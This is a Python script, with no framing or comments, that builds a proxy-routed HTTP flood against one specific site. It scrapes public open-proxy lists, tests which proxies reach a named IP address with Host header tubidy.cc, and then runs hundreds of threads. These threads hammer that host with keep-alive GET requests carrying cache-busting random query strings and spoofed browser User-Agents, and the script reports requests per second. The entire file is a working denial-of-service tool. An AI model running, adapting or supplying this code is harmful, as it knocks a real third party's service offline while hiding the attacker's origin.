import concurrent.futures,random,socket,time,urllib.request,os,threading
DUR=float(os.environ.get('DUR','70')); REPEAT=int(os.environ.get('REPEAT','2')); TESTN=int(os.environ.get('TESTN','500'))
URLS=['https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt','https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt','https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/protocols/http/data.txt','https://raw.githubusercontent.com/roosterkid/openproxylist/main/HTTPS_RAW.txt']
lines=set()
for u in URLS:
    try:
        txt=urllib.request.urlopen(u,timeout=10).read().decode(errors='ignore')
        for l in txt.splitlines():
            l=l.strip().split(' ')[0]
            if ':' in l and l.count(':')==1:
                h,p=l.split(':')
                if p.isdigit() and 0<int(p)<65536: lines.add((h,int(p)))
    except Exception: pass
lines=list(lines); random.shuffle(lines); sample=lines[:TESTN]
def test(hp):
    h,p=hp
    try:
        s=socket.create_connection((h,p),timeout=3)
        s.sendall(b'GET http://51.222.249.133/robots.txt?pl=1 HTTP/1.1\r\nHost: tubidy.cc\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n')
        data=s.recv(300); s.close(); first=data.split(b'\r\n')[0]
        if b' 301' in first or b' 200' in first or b' 302' in first: return hp
    except Exception: pass
    return None
with concurrent.futures.ThreadPoolExecutor(max_workers=120) as ex:
    res=[r for r in ex.map(test,sample) if r]
print('found',len(res),'of',len(sample),flush=True)
proxies=res*REPEAT
paths=['/robots.txt','/sitemap.xml','/faq/','/terms-of-use/','/contact/','/privacy-policy/']
end=time.time()+DUR; total=[0]; errs=[0]
def read_resp(s):
    buf=b''
    while b'\r\n\r\n' not in buf:
        d=s.recv(4096)
        if not d: return False
        buf+=d
    head,body=buf.split(b'\r\n\r\n',1); cl=0; chunked=False
    for line in head.split(b'\r\n')[1:]:
        if line.lower().startswith(b'content-length:'):
            try: cl=int(line.split(b':')[1].strip())
            except: cl=0
        if b'chunked' in line.lower(): chunked=True
    if chunked:
        while b'0\r\n\r\n' not in body:
            d=s.recv(4096)
            if not d: break
            body+=d
    else:
        while len(body)<cl:
            d=s.recv(4096)
            if not d: break
            body+=d
    return b'connection: close' not in head.lower()
def worker(pp,k):
    h,p=pp.split(':')[:2]; p=int(p)
    while time.time()<end:
        s=None
        try:
            s=socket.create_connection((h,p),timeout=3); s.settimeout(4)
            while time.time()<end:
                path=random.choice(paths)+'?px='+str(random.getrandbits(48))+str(k)
                req=f'GET http://51.222.249.133{path} HTTP/1.1\r\nHost: tubidy.cc\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36\r\nAccept: */*\r\nConnection: keep-alive\r\n\r\n'.encode()
                s.sendall(req); alive=read_resp(s); total[0]+=1; k+=1
                if not alive: break
        except Exception:
            errs[0]+=1
        finally:
            try: s.close()
            except: pass
threads=[threading.Thread(target=worker,args=(f'{h}:{p}',k),daemon=True) for k,(h,p) in enumerate(proxies)]
t0=time.time()
for t in threads: t.start()
for t in threads: t.join()
dt=time.time()-t0
print(f'LIVE proxies={len(proxies)} reqs={total[0]} errs={errs[0]} dt={dt:.1f} rps={total[0]/dt:.1f}',flush=True)
